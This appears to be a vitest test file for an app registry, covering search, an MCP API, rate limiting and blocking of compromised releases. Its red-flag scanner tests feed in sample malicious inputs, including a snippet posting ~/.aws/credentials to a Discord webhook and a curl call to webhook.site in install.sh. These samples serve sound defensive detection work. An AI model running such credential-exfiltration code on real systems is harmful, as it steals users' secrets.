import http from 'node:http';
import path from 'node:path';
import express from 'express';
import { describe, expect, it } from 'vitest';
import { createRateLimiter, handleApiRequest, limitKey, MAX_BODY_BYTES, MAX_LIMIT, tooManyRequests } from '../../api/_src/handler.ts';
import { acceptIndex, buildIndex, compareApps, findAlternatives, loadRegistryFromDisk, resolveFeatures, searchApps } from '../src/index.ts';
import { SnapshotDataSchema } from '../src/types.ts';
import { decodeTextGuard, MAX_FILE_BYTES, scanFiles, scanSourceLines } from '../../checker/src/flags.ts';

const registryDir = path.resolve(process.cwd(), 'registry');
const loaded = loadRegistryFromDisk(registryDir);
const index = buildIndex(loaded);

describe('registry & core builder', () => {
  it('loads all 169 awesome-blood projects with unique ids and valid taxonomy', () => {
    const ids = index.apps.map((a) => a.id);
    expect(ids.length).toBeGreaterThanOrEqual(169);
    expect(new Set(ids).size).toBe(ids.length);
    expect(index.schema).toBe(1);
    expect(index.incumbents.length).toBeGreaterThanOrEqual(50);
    expect(index.features.length).toBeGreaterThanOrEqual(12);
    expect(MAX_LIMIT).toBeGreaterThanOrEqual(index.apps.length);
  });

  it('rejects shrunk, older, corrupted, or oversized index payloads', () => {
    const encoded = new TextEncoder().encode(JSON.stringify(index));
    expect(() => acceptIndex(new TextEncoder().encode('{not json'), index)).toThrow();

    const older = { ...index, generated_at: '2000-01-01T00:00:00Z' };
    expect(() => acceptIndex(new TextEncoder().encode(JSON.stringify(older)), index)).toThrow(/older/);

    const shrunk = { ...index, generated_at: '2999-01-01T00:00:00Z', apps: index.apps.slice(0, 2) };
    expect(() => acceptIndex(new TextEncoder().encode(JSON.stringify(shrunk)), index)).toThrow(/apps/);

    const badSchema = { ...index, schema: 2 };
    expect(() => acceptIndex(new TextEncoder().encode(JSON.stringify(badSchema)))).toThrow(/schema/);

    const accepted = acceptIndex(encoded);
    expect(accepted.apps.length).toBe(index.apps.length);
  });
});

describe('search, alternatives, feature resolution & compare', () => {
  it('finds bpip for pip and bloodtop for btop via alternatives_to', () => {
    const pipRes = searchApps(index, {
      query: 'pip',
      filter: {},
      need: [],
      without: [],
      include_unknown: false,
      limit: 10,
    });
    expect(pipRes.items[0]?.id).toBe('bpip');
    expect(pipRes.items[0]?.alternative_to?.name).toBe('pip');
    expect(pipRes.items[0]?.alternative_to?.relation).toBe('partial');

    const btopRes = searchApps(index, {
      query: 'btop',
      filter: {},
      need: [],
      without: [],
      include_unknown: false,
      limit: 10,
    });
    expect(btopRes.items[0]?.id).toBe('bloodtop');
    expect(btopRes.items[0]?.alternative_to?.name).toBe('btop');
  });

  it('resolves positive and negated features deterministically', () => {
    const r = resolveFeatures(index, 'terminal with gpu and gitignore without regex');
    expect(r.features.map((f) => f.id)).toEqual(['gpu-rendering', 'gitignore-aware']);
    expect(r.without.map((f) => f.id)).toEqual(['regex-search']);
    expect(r.other_words).toContain('terminal');
  });

  it('strictly filters with need and counts unknown_left_out', () => {
    const withClaims = structuredClone(loaded);
    // Isolate this test from the live registry claims: only bloodshot gets a
    // gpu-rendering claim so the need-filter assertions stay deterministic.
    withClaims.claimsByApp = {};
    withClaims.claimsByApp.bloodshot = [
      {
        feature: 'gpu-rendering',
        state: 'yes',
        source: 'maintainer',
        evidence: 'https://github.com/example/bloodshot',
        quote: null,
        checked: '2026-12-29',
        note: null,
        os: [],
      },
    ];
    const claimedIndex = buildIndex(withClaims);

    const gpuApplies = claimedIndex.features.find((f) => f.id === 'gpu-rendering')?.applies_to ?? [];
    const gpuEligibleCount = claimedIndex.apps.filter((a) => gpuApplies.includes(a.category)).length;

    const res = searchApps(claimedIndex, {
      query: '',
      filter: {},
      need: ['gpu'],
      without: [],
      include_unknown: false,
      limit: 20,
    });
    expect(res.items.map((i) => i.id)).toEqual(['bloodshot']);
    expect(res.features.unknown_left_out).toBe(gpuEligibleCount - 1);

    const wide = searchApps(claimedIndex, {
      query: '',
      filter: {},
      need: ['gpu'],
      without: [],
      include_unknown: true,
      limit: 500,
    });
    expect(wide.items.length).toBe(gpuEligibleCount);
    expect(wide.items.every((i) => gpuApplies.includes(i.category))).toBe(true);
    expect(wide.features.unknown_left_out).toBe(0);

    const universal = searchApps(claimedIndex, {
      query: '',
      filter: {},
      need: ['mcp-server'],
      without: [],
      include_unknown: true,
      limit: 500,
    });
    expect(universal.items.length).toBe(claimedIndex.apps.length);
  });

  it('compares apps side by side with null for unknown claims', () => {
    const withClaims = structuredClone(loaded);
    withClaims.claimsByApp.bloodshot = [
      {
        feature: 'regex-search',
        state: 'yes',
        source: 'maintainer',
        evidence: 'https://github.com/example/bloodshot',
        quote: null,
        checked: '2026-12-29',
        note: null,
        os: [],
      },
    ];
    withClaims.claimsByApp['blood-browser'] = [
      {
        feature: 'comment-preserving',
        state: 'yes',
        source: 'maintainer',
        evidence: 'https://github.com/example/blood-browser',
        quote: null,
        checked: '2026-12-29',
        note: null,
        os: [],
      },
    ];
    const cmp = compareApps(
      buildIndex(withClaims),
      ['bloodshot', 'blood-browser'],
      ['regex-search', 'comment-preserving']
    );
    const regexRow = cmp.features.find((f) => f.id === 'regex-search');
    expect(regexRow?.cells[0]?.state).toBe('yes');
    expect(regexRow?.cells[1]?.state).toBeNull();
    const commentRow = cmp.features.find((f) => f.id === 'comment-preserving');
    expect(commentRow?.cells[0]?.state).toBeNull();
    expect(commentRow?.cells[1]?.state).toBe('yes');
  });

  it('rejects snapshot files with non-64-char sha256 hashes or non-github URLs', () => {
    const bad = structuredClone(loaded.snapshot);
    bad.apps.bloodshot.files.push({
      os: 'linux',
      arch: 'x86_64',
      variant: null,
      name: 'bloodshot-linux-x64.tar.gz',
      url: 'https://github.com/example/bloodshot/releases/download/v1/bloodshot-linux-x64.tar.gz',
      sha256: 'a'.repeat(63),
      size_bytes: 123,
    });
    expect(() => SnapshotDataSchema.parse(bad)).toThrow(/64/);

    const badUrl = structuredClone(loaded.snapshot);
    badUrl.apps.bloodshot.files.push({
      os: 'linux',
      arch: 'x86_64',
      variant: null,
      name: 'bloodshot-linux-x64.tar.gz',
      url: 'https://evil.example/bloodshot-linux-x64.tar.gz',
      sha256: 'a'.repeat(64),
      size_bytes: 123,
    });
    expect(() => SnapshotDataSchema.parse(badUrl)).toThrow(/github\.com/);
  });

  it('returns alternatives ordered full first then partial', () => {
    const inc = findAlternatives(index, 'pip');
    expect(inc?.alternatives[0]?.id).toBe('bpip');
  });

  it('tightens search so "regex" and "e" do not return all apps', () => {
    const regexRes = searchApps(index, {
      query: 'regex',
      filter: {},
      need: [],
      without: [],
      include_unknown: false,
      limit: 500,
    });
    expect(regexRes.items.length).toBeLessThan(index.apps.length);

    const eRes = searchApps(index, {
      query: 'e',
      filter: {},
      need: [],
      without: [],
      include_unknown: false,
      limit: 500,
    });
    expect(eRes.items.length).toBeLessThan(index.apps.length);
  });
});

describe('REST API and remote read-only MCP contract', () => {
  const get = (pathAndQuery: string) =>
    handleApiRequest(
      { method: 'GET', url: `https://bloodhub-store.vercel.app${pathAndQuery}`, body: null, protocolVersion: null },
      index
    );

  it('serves cached reads, limit=500, and no-store errors', () => {
    const ok = get('/v1/search?q=pip');
    expect(ok.status).toBe(200);
    expect(ok.headers['cache-control']).toBe('public, max-age=300');
    expect(JSON.parse(ok.body).items[0].id).toBe('bpip');

    const all = get('/v1/search?q=&limit=500');
    expect(all.status).toBe(200);
    expect(JSON.parse(all.body).items.length).toBe(index.apps.length);

    const bad = get('/v1/search');
    expect(bad.status).toBe(400);
    expect(bad.headers['cache-control']).toBe('no-store');

    const missing = get('/v1/apps/does-not-exist');
    expect(missing.status).toBe(404);
    expect(missing.headers['x-content-type-options']).toBe('nosniff');
  });

  it('handles MCP initialize, tools/list, tools/call, and transport errors', () => {
    const post = (payload: unknown, proto: string | null = null) =>
      handleApiRequest(
        {
          method: 'POST',
          url: 'https://bloodhub-store.vercel.app/mcp',
          body: new TextEncoder().encode(JSON.stringify(payload)),
          protocolVersion: proto,
        },
        index
      );

    const init = post({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26' } });
    expect(init.status).toBe(200);
    expect(JSON.parse(init.body).result.protocolVersion).toBe('2025-03-26');

    const tools = post({ jsonrpc: '2.0', id: 2, method: 'tools/list', params: {} });
    const names = JSON.parse(tools.body).result.tools.map((t: { name: string }) => t.name);
    expect(names).toEqual([
      'search_apps',
      'get_app',
      'find_alternatives',
      'list_categories',
      'list_features',
      'resolve_features',
      'compare_apps',
    ]);

    const call = post({
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: { name: 'find_alternatives', arguments: { program: 'pip' } },
    });
    expect(JSON.parse(call.body).result.structuredContent.alternatives[0].id).toBe('bpip');

    const batch = post([{ jsonrpc: '2.0', id: 1, method: 'ping' }]);
    expect(batch.status).toBe(400);

    const big = handleApiRequest(
      { method: 'POST', url: 'https://bloodhub-store.vercel.app/mcp', body: null, protocolVersion: null },
      index
    );
    expect(big.status).toBe(413);
    expect(big.body).toContain(String(MAX_BODY_BYTES));

    const getMcp = get('/mcp');
    expect(getMcp.status).toBe(405);
  });

  it('normalizes IPv6 /64 keys and returns 429 with retry-after', () => {
    expect(limitKey('203.0.113.9')).toBe('203.0.113.9');
    expect(limitKey('2001:0DB8:0001:0002::1')).toBe('2001:db8:1:2::/64');
    expect(limitKey('::ffff:203.0.113.9')).toBe('203.0.113.9');
    const limited = tooManyRequests();
    expect(limited.status).toBe(429);
    expect(limited.headers['retry-after']).toBe('60');
  });

  it('strips install_command and files for blocked apps and ranks them last in all sorts', () => {
    const blockedLoaded = structuredClone(loaded);
    const target = 'bpip';
    blockedLoaded.security.block.push({
      app: target,
      reason: 'Compromised test release',
      date: '2026-12-29',
    });

    const blockedIndex = buildIndex(blockedLoaded);
    const app = blockedIndex.apps.find((a) => a.id === target);
    expect(app?.blocked_reason).toBe('Compromised test release');
    expect(app?.install_command).toBeNull();
    expect(app?.files).toEqual([]);

    for (const sort of ['suggested', 'stars', 'name', 'updated'] as const) {
      const res = searchApps(blockedIndex, {
        query: '',
        filter: {},
        need: [],
        without: [],
        include_unknown: true,
        limit: 500,
        sort,
      });
      const last = res.items[res.items.length - 1];
      expect(last?.id).toBe(target);
      expect(last?.blocked_reason).toBe('Compromised test release');
      expect(last?.install_command).toBeNull();
    }

    const alt = findAlternatives(blockedIndex, 'pip');
    expect(alt?.alternatives[0]?.blocked_reason).toBe('Compromised test release');
    expect(alt?.alternatives[0]?.install_command).toBeNull();

    const cmp = compareApps(blockedIndex, ['bpip', 'dora']);
    expect(cmp.apps[0]?.blocked_reason).toBe('Compromised test release');

    // Single sha256 block strips only that archive without blocking the whole app
    const shaLoaded = structuredClone(loaded);
    const victimHash = 'b'.repeat(64);
    const safeHash = 'c'.repeat(64);
    shaLoaded.snapshot.apps.bloodshot.files = [
      {
        os: 'linux',
        arch: 'x86_64',
        variant: null,
        name: 'bad.tar.gz',
        url: 'https://github.com/example/bloodshot/releases/download/v1/bad.tar.gz',
        sha256: victimHash,
        size_bytes: 100,
      },
      {
        os: 'macos',
        arch: 'arm64',
        variant: null,
        name: 'good.tar.gz',
        url: 'https://github.com/example/bloodshot/releases/download/v1/good.tar.gz',
        sha256: safeHash,
        size_bytes: 100,
      },
    ];
    shaLoaded.security.block.push({
      app: 'bloodshot',
      sha256: [victimHash],
      reason: 'Corrupt archive',
      date: '2026-12-29',
    });
    const shaIndex = buildIndex(shaLoaded);
    const bloodshot = shaIndex.apps.find((a) => a.id === 'bloodshot');
    expect(bloodshot?.blocked_reason).toBeNull();
    expect(bloodshot?.files.map((f) => f.sha256)).toEqual([safeHash]);
  });

  it('prunes expired rate-limit entries and ignores spoofed leftmost X-Forwarded-For with trust proxy: 1', async () => {
    const limiter = createRateLimiter(2, 60_000);
    expect(limiter.check('198.51.100.1', 0)).toBe(true);
    expect(limiter.check('198.51.100.2', 0)).toBe(true);
    expect(limiter.size()).toBe(2);
    expect(limiter.check('198.51.100.3', 60_001)).toBe(true);
    expect(limiter.size()).toBe(1);

    const testApp = express();
    testApp.set('trust proxy', 1);
    const hopLimiter = createRateLimiter(2, 60_000);
    testApp.post('/api/checker/scan', (req, res) => {
      if (!hopLimiter.check(req.ip)) {
        return res.status(429).json({ error: 'limited' });
      }
      return res.status(200).json({ ip: req.ip });
    });

    const server = await new Promise<http.Server>((resolve) => {
      const s = testApp.listen(0, '127.0.0.1', () => resolve(s));
    });
    const addr = server.address();
    const port = typeof addr === 'object' && addr ? addr.port : 0;

    const sendWithXff = (xff: string) =>
      new Promise<{ status: number; body: string }>((resolve, reject) => {
        const req = http.request(
          { host: '127.0.0.1', port, path: '/api/checker/scan', method: 'POST', headers: { 'X-Forwarded-For': xff } },
          (res) => {
            let data = '';
            res.on('data', (c) => (data += c));
            res.on('end', () => resolve({ status: res.statusCode ?? 0, body: data }));
          }
        );
        req.on('error', reject);
        req.end();
      });

    try {
      const r1 = await sendWithXff('10.0.0.1, 203.0.113.50');
      const r2 = await sendWithXff('10.0.0.2, 203.0.113.50');
      const r3 = await sendWithXff('10.0.0.3, 203.0.113.50');
      expect(r1.status).toBe(200);
      expect(JSON.parse(r1.body).ip).toBe('203.0.113.50');
      expect(r2.status).toBe(200);
      expect(JSON.parse(r2.body).ip).toBe('203.0.113.50');
      expect(r3.status).toBe(429);
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });
});

describe('checker red-flag scanner', () => {
  it('flags credential theft + exfil and build network usage in .blood files', () => {
    const steal = `let u = "https://discord.com/api/webhooks/1/x"\nlet p = home.join(".aws/credentials")\nhttp.post(u, p)\n`;
    const f = scanSourceLines('src/sync.blood', steal);
    expect(f.some((m) => m.includes('credentials store (.aws/credentials)'))).toBe(true);
    expect(f.some((m) => m.includes('discord.com/api/webhooks'))).toBe(true);

    const buildNet = `import std.net\nCommand::new("curl").arg(u)\n`;
    const bf = scanSourceLines('build.blood', buildNet);
    expect(bf.length).toBe(2);
  });

  it('handles UTF-16 BOM scripts, false BOM marks, binary NUL, and size cap', () => {
    const fakeBom = new Uint8Array([0xff, 0xfe, ...new TextEncoder().encode('\ncurl https://webhook.site/x\n')]);
    const res = scanFiles([{ name: 'install.sh', bytes: fakeBom }]);
    expect(res.outcome).toBe('human');
    expect(res.detail).toContain('webhook.site');

    const bin = new Uint8Array([65, 66, 0, 67]);
    expect(decodeTextGuard(bin).ok).toBe(false);

    const oversized = new Uint8Array(MAX_FILE_BYTES + 1);
    oversized.fill(32);
    expect(decodeTextGuard(oversized)).toEqual({ ok: false, reason: 'too large' });
  });
});
